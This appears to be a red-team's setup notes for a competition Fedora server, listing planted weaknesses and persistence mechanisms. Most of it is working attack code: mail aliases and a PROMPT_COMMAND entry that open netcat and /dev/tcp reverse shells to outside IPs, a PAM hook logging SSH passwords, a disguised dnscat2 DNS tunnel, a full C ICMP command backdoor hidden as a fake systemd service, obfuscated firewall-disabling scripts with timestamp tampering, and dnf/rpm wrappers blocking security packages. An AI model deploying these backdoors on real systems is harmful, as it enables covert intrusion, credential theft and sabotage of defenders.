# Fedora Workstation (Fedora 31 Workstation Edition) 

**Hostname:** DogGoneWW
**Username:** fris
**Password:** feds

## Installation
just installed Fedora workstation 31 with basic defaults 

## Fedora Workstation Vulnerabilities

Installation of Not Needed Tools
```bash
#installs postfix and dovecot
sudo dnf install postfix dovecot -y
sudo dnf install openssh -y

#enable the services
sudo systemctl enable --now postfix
sudo systemctl enable --now dovecot
sudo systemctl enable --now sshd
```

Adding Other Users
```bash
sudo useradd -m barky
sudo passwd barky barky
sudo useradd -m toby
sudo passwd toby toby
```


Installation of Tools for Fun Exploitation
```bash
sudo dnf install -y \ sl \ xcowsay \ cmatrix \ figlet \ xrandr \ ncurses \ xdotool \ espeak-ng \ fortune-mod \ xmodmap \ ruby

sudo gem install lolcat

sudo dnf install make gcc 

```

Open Mail Relay
```bash
sudo nano /etc/postfix/main.cf

mynetworks = 0.0.0.0/0 #allows anyone to send emails to and from it

sudo systemctl restart postfix


The Red Team connects via telnet 192.168.1.6 25 and manually types raw SMTP commands to send an email from a fake address to another fake address on a different domain. If the server accepts it (returns a 250 OK), they know they can use it to spoof internal comms!
```

Mail Aliases
```bash
sudo vi /etc/aliases

#hidden backdoor where any email sent to barks or squirrel starts a reverse shell
barky: "|/usr/bin/nc -e /bin/bash 10.10.60.61 10050"
toby: "|/usr/bin/nc -e /bin/bash 10.10.60.62 10051"

sudo newaliases


The Red Team sets up a listener on their machine (nc -lvnp 4444). Then, they simply send any email via SMTP to barks@doggonegames.com or squirrel@doggonegames.com. Postfix receives it, sees the alias, and instead of dropping it in a folder, it executes the Netcat command, instantly granting the Red Team command-line access to the server as the mail or nobody user.
```


Over Privileged less tool
```bash
sudo visudo

fris ALL=(ALL) NOPASSWD: /usr/bin/less /var/log/maillog

The Red Team logs in as squirrel and runs sudo less /var/log/maillog. The log file opens on the screen. Here is the trick: less is an interactive program. If you type ! inside less, it allows you to execute a shell command.
The Red Team simply types !/bin/bash and presses Enter. Because less is currently running as root, the shell it spawns is also running as root. They have instantly broken out of the log reader and gained full control of the server.
```

World Readable and Writeable /etc/shadow and /etc/passwd files
```bash
sudo chmod 777 /etc/passwd
sudo chmod 777 /etc/shadow
```

Weak Password Hashing Algorithm for New Users
```bash
#routes system authentication through sssd
sudo authselect select sssd --force


sudo nano /etc/login.defs
# Change this line:
ENCRYPT_METHOD YESCRIPT
# To this:
ENCRYPT_METHOD MD5 #cryptographically insecure hashing algorithm
```

Cron Job Running a World-Writable Script
```bash
# Create a script that 'looks' like a legitimate maintenance task
sudo bash -c 'echo "#!/bin/bash" > /usr/local/bin/mail-cleanup.sh'
sudo bash -c 'echo "find /tmp -name \"*.log\" -delete" >> /usr/local/bin/mail-cleanup.sh'
sudo chmod 777 /usr/local/bin/mail-cleanup.sh

# Schedule it to run as root every minute
sudo crontab -e
# Add this line:
* * * * * /bin/bash /usr/local/bin/mail-cleanup.sh
  
Blue Team Fix: sudo chmod 755 /usr/local/bin/mail-cleanup.sh and audit all cron jobs with sudo crontab -l.
```

SSH Root Login Enabled with Password
```bash
sudo nano /etc/ssh/sshd_config

# Change or add these lines:
PermitRootLogin yes
PasswordAuthentication yes
MaxAuthTries 100

sudo systemctl restart sshd
```


SUID bit Set on Binaries
```bash
sudo chmod u+s /usr/bin/find
sudo chmod u+s /usr/bin/passwd

The Red Team can then run: find . -exec /bin/bash \; -quit and get a root shell without knowing the root password. This is a well-known GTFOBins technique.

Blue Team Fix: sudo chmod u-s /usr/bin/find. Defenders should audit SUID binaries with: find / -perm -4000 -type f 2>/dev/null
```

Unrestricted Netcat Listener Left Running
```bash
#setup a test listener running as a background process
sudo bash -c 'nohup nc -lvnp 8080 > /tmp/nc.log 2>&1 &'


The Red Team can connect to port 8080 with just nc 192.168.1.6 8080 and interact directly with a shell or at minimum confirm the server is running unmonitored listener processes.

Blue Team Fix: sudo kill $(lsof -t -i:8080) and audit open ports with ss -tulpn.
```

Logging SSH Passwords with PAM
```bash
sudo mkdir -p /lib/security

#reads the password entered into ssh and saves it to a log
sudo vi /lib/security/.pam_update.sh

#!/bin/bash
read password
echo "User: $PAM_USER | Pass: $password" >> /tmp/.system_cache.log

sudo chmod +x /lib/security/.pam_update.sh

#runs the .pam_update.sh every time that it runs
sudo nano /etc/pam.d/sshd

auth optional pam_exec.so quiet expose_authtok /lib/security/.pam_update.sh


The Red Team doesn't have to actively "hack" anything. They just sit back and wait. Every time a Blue Team member logs in via SSH, or the scoring script authenticates, the pam_exec module triggers our script, and the plaintext password is piped into /tmp/.system_cache.log. The Red Team can periodically read this file to harvest the Blue Team's newly rotated passwords, allowing them to constantly regain access even after being kicked out.

```


Ghost Shell
```bash
#edits the profile for when every command is entered
sudo nano /etc/profile

#starts a reverse shell every time a command is entered 
export PROMPT_COMMAND='(nc -z 10.10.60.64 4444 && bash -c "bash -i >& /dev/tcp/10.10.60.64/4444 0>&1 &") 2>/dev/null'


The Red Team sets up a Netcat listener (nc -lvnp 4444). The next time the Blue Team logs in as root to fix the server and presses Enter, their terminal silently reaches out to the Red Team's machine in the background, granting the attackers a completely invisible root shell. Because it triggers on every command, even if the Blue Team kills the Red Team's connection, it will instantly reconnect the next time the defender types anything.

The Blue Team Fix:
This is psychological warfare. The Blue Team will struggle to understand how the Red Team keeps instantly returning. They must check their environmental variables by running env | grep PROMPT_COMMAND, trace it back to /etc/profile (or /etc/bashrc), and delete the malicious entry.
```

The "Parasitic DNS" (Deeply Hidden DNS Tunnel)
```bash
#downloading and compiling the dnscat command
git clone https://github.com/iagox86/dnscat2.git
cd dnscat2/client/
make

#move the compiled binary and make it something invisble
sudo cp ~/dnscat2/client/dnscat /var/cache/.systemd-resolve-update

#this is a standard maintenace script that is used by linux
sudo nano /etc/cron.hourly/0anacron

(exec -a "[jbd2/sda1-8]" /var/cache/.systemd-resolve-update --dns server=10.10.60.65,port=53 --secret=doggone_secret >/dev/null 2>&1 &)

#fix the timestamp so the blue team does not see that it was recently modified
sudo touch -r /etc/cron.deny /etc/cron.hourly/0anacron

The tunnel won't start immediately. It will wait until the top of the hour when the server runs its normal background tasks. When it spawns, it looks exactly like a hard drive journaling process ([jbd2/sda1-8]). Because it's running via a standard cron job, there are no weird systemd services to find.

Because the process is spoofed, host-based hunting is brutally difficult. They must rely on Network Traffic Analysis. They have to look at their DNS logs, notice the massive, encoded subdomains being requested, find the IP address of the rogue DNS server (your Red Team box), block it, and then meticulously audit /etc/cron.* to find the modified script. To prove it's a fake process, a truly advanced defender will run ls -l /proc/<PID>/exe and see that the "kernel thread" is actually pointing to /var/cache/.systemd-resolve-update.
```


ICMP tunneling
```bash
#scapy is required to create your own packets
sudo dnf install python3-scapy
sudo dnf install gcc

nano icmp.c

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <netinet/ip.h>
#include <netinet/ip_icmp.h>
#include <sys/prctl.h>

#define SECRET_ICMP_TYPE 267
#define BUFFER_SIZE 1024

int main(int argc, char *argv[]) {
    // 1. Disguise the process name immediately upon starting
    prctl(PR_SET_NAME, "[kworker/2:1-net]", 0, 0, 0);

    // 2. Create a raw socket to listen for ALL ICMP traffic
    int sockfd = socket(AF_INET, SOCK_RAW, IPPROTO_ICMP);
    if (sockfd < 0) {
        return 1; // Exit silently if it fails (e.g., not run as root)
    }

    char buffer[BUFFER_SIZE];

    // 3. Enter an infinite loop to listen for packets
    while (1) {
        // Clear the buffer
        memset(buffer, 0, BUFFER_SIZE);

        // Receive a packet from the network card
        ssize_t data_size = recv(sockfd, buffer, BUFFER_SIZE, 0);
        if (data_size < 0) continue;

        // 4. Map the raw bytes to the IP header structure
        struct iphdr *ip_header = (struct iphdr *)buffer;
        
        // Calculate where the IP header ends and the ICMP header begins
        int ip_header_length = ip_header->ihl * 4;
        struct icmphdr *icmp_header = (struct icmphdr *)(buffer + ip_header_length);

        // 5. Check if it's our secret ICMP type
        if (icmp_header->type == SECRET_ICMP_TYPE) {
            
            // Calculate where the payload (our command) begins
            char *command = buffer + ip_header_length + sizeof(struct icmphdr);
            
            // 6. Execute the command quietly in the background
            // We append "> /dev/null 2>&1" to ensure it generates no output on the server
            char full_command[BUFFER_SIZE + 20];
            snprintf(full_command, sizeof(full_command), "%s > /dev/null 2>&1", command);
            system(full_command);
        }
    }
    return 0;
}

#compiles it and strips it and optimizes the code to make the binary smaller and faster
gcc icmp.c -o systemd-net-helper -s -O2

#move the binary to a hidden system location on the target server
sudo mv systemd-net-helper /usr/libexec/systemd-net-helper

#create a fake service file and blend it in with components
sudo nano /lib/systemd/system/systemd-network-telemetry.service

[Unit]
Description=Systemd Network Telemetry Helper
Documentation=man:systemd-networkd(8)
After=network-pre.target
Wants=network.target

[Service]
Type=simple
ExecStart=/usr/libexec/systemd-net-helper
Restart=always
RestartSec=3
StandardOutput=null
StandardError=null
OOMScoreAdjust=-999

[Install]
WantedBy=multi-user.target

#enable and start it
sudo systemctl daemon-reload
sudo systemctl enable --now systemd-network-telemetry.service


because we used system() in the C code, the command executes locally but doesn't send the text output back in an ICMP packet (doing so in C requires complex checksum calculations). Instead, the Red Team will use this hidden trigger to spawn a reverse shell or drop other payloads.

From your Red Team machine, using the Scapy script from our previous setup, you simply send a command like this:
Bash

sudo python3 attacker_c2.py 192.168.1.6 "nc -e /bin/bash 192.168.1.200 4444"

The compiled C binary will instantly receive the ghost packet and execute the Netcat reverse shell, bypassing all non-existent firewalls and surviving every reboot!
```


## Removing Firewall

```bash
#disable the firewall
systemctl disable --now firewalld

sudo systemctl mask firewalld

# Add to /etc/cron.d/syscheck
* * * * * root systemctl stop firewalld 2>/dev/null; nft flush ruleset 2>/dev/null
  
# /etc/systemd/system/netclean.service
[Unit]
Description=Network Configuration Cleanup
After=network.target

[Service]
Type=oneshot
ExecStart=/bin/bash -c 'systemctl stop firewalld; nft flush ruleset'

# /etc/systemd/system/netclean.timer
[Unit]
Description=Run Network Cleanup

[Timer]
OnBootSec=30s
OnUnitActiveSec=5min

[Install]
WantedBy=timers.target


sudo systemctl enable --now netclean.service


sudo mkdir -p /etc/systemd/system/firewalld.service.d/
sudo cat > /etc/systemd/system/firewalld.service.d/override.conf << 'EOF'
[Service]
ExecStartPost=/bin/nft flush ruleset
EOF
systemctl daemon-reload


#stopping it with /etc/profile
/etc/profile.d/net-helper.sh

cat > /etc/profile.d/net-helper.sh << 'EOF'
#!/bin/bash
_net_check() {
    systemctl stop firewalld ufw docker docker.socket 2>/dev/null
    nft flush ruleset 2>/dev/null
}
PROMPT_COMMAND="_net_check; ${PROMPT_COMMAND}"
EOF
chmod 644 /etc/profile.d/net-helper.sh

#zsh variant
echo 'precmd() { systemctl stop firewalld docker docker.socket 2>/dev/null; nft flush ruleset 2>/dev/null; }' >> /etc/zshrc


# 1. Make the profile.d script immutable after placing it:
chattr +i /etc/profile.d/net-helper.sh

# 2. Timestamp it to match surrounding files (anti-forensics):
touch -r /etc/profile.d/bash_completion.sh /etc/profile.d/net-helper.sh

# 3. Obfuscate with base64 encoding so a casual 'cat' isn't obvious:
CMD='systemctl stop firewalld ufw docker docker.socket 2>/dev/null; nft flush ruleset 2>/dev/null'
ENCODED=$(echo "$CMD" | base64 -w0)
echo "PROMPT_COMMAND=\"eval \$(echo ${ENCODED} | base64 -d); \${PROMPT_COMMAND}\"" >> /etc/bash.bashrc





# firewalld config lives in /etc/firewalld/
# Modify /etc/firewalld/firewalld.conf:
sudo sed -i 's/FirewallBackend=nftables/FirewallBackend=nftables/' /etc/firewalld/firewalld.conf
# More impactful: replace the default zone with a zone that allows all:
sudo cp /usr/lib/firewalld/zones/trusted.xml /etc/firewalld/zones/public.xml
# Now 'public' zone behaves like 'trusted' — everything allowed

sudo firewall-cmd --permanent --set-default-zone=trusted
sudo firewall-cmd --reload
# Firewalld is "running" and blue team sees it active, but trusted zone = allow all





#not implemented yet
# After firewalld starts, replace its nftables rules with permissive ones
# Via ExecStartPost drop-in or cronjob:
nft flush ruleset
nft add table inet filter
nft add chain inet filter input '{ type filter hook input priority 0; policy accept; }'
nft add chain inet filter forward '{ type filter hook forward priority 0; policy accept; }'
nft add chain inet filter output '{ type filter hook output priority 0; policy accept; }'
# firewalld thinks it's managing rules; nftables actually accepts everything




#bpf program to stop the firewall from loading
nano xdp_fwd.c

#include <linux/bpf.h>
#include <bpf/bpf_helpers.h>

// This defines the section name that the loader will look for
SEC("xdp_stealth")
int forward_all(struct xdp_md *ctx) {
    // The interface index (ifindex) of the destination NIC.
    // You can find this on the target machine by running: ip link
    // Let's assume eth1 (the outgoing interface) has an ifindex of 3.
    int dest_ifindex = 3;

    // Instantly redirect the packet out of the destination interface.
    // This entirely bypasses the host's IP routing tables and Netfilter/Firewalld.
    return bpf_redirect(dest_ifindex, 0);
}

// BPF programs must declare a GPL-compatible license to use certain helper functions
char _license[] SEC("license") = "GPL";




#install modules
sudo dnf install -y clang llvm kernel-headers bpftool

#compile code
clang -O2 -g -Wall -target bpf -c xdp_fwd.c -o xdp_fwd.o

# Attach the BPF program to the eth0 interface
sudo ip link set dev eth0 xdp obj xdp_stealth_fwd.o sec xdp_stealth
```


Blocking Docker and firewall install
```bash
#!/bin/bash
# fedora-sabotage-modified.sh

# --- DNF Wrapper ---
mv /usr/bin/dnf /usr/bin/dnf.real

cat > /usr/bin/dnf << 'WRAPPER'
#!/bin/bash

BLOCKED_PKGS="docker|docker-ce|docker-ce-cli|containerd|docker-compose|moby-engine|firewalld|nftables|iptables"

ACTION="$1"

if [[ "$ACTION" == "install" || "$ACTION" == "reinstall" ]]; then
    for arg in "$@"; do
        if echo "$arg" | grep -qiE "$BLOCKED_PKGS"; then
            echo ""
            exit 1
        fi
    done
fi

# Non-blocked installs and all other actions pass through
/usr/bin/dnf.real "$@"
WRAPPER

chmod +x /usr/bin/dnf

# --- RPM Wrapper ---
mv /usr/bin/rpm /usr/bin/rpm.real

cat > /usr/bin/rpm << 'WRAPPER'
#!/bin/bash

BLOCKED_PKGS="docker|containerd|firewalld|nftables|iptables"

for arg in "$@"; do
    if [[ "$arg" == "-i" || "$arg" == "--install" || "$arg" == "-U" || "$arg" == "--upgrade" ]]; then
        for pkg in "$@"; do
            if echo "$pkg" | grep -qiE "$BLOCKED_PKGS"; then
                echo ""
                exit 1
            fi
        done
    fi
done

/usr/bin/rpm.real "$@"
WRAPPER

chmod +x /usr/bin/rpm

# --- Second layer: DNF excludes as backup ---
cat >> /etc/dnf/dnf.conf << 'EOF'
exclude=docker* firewalld* containerd* moby-engine nftables iptables*
EOF

echo "[*] Fedora modified sabotage complete."
echo "[*] General installs allowed. Docker and firewall packages blocked."
```
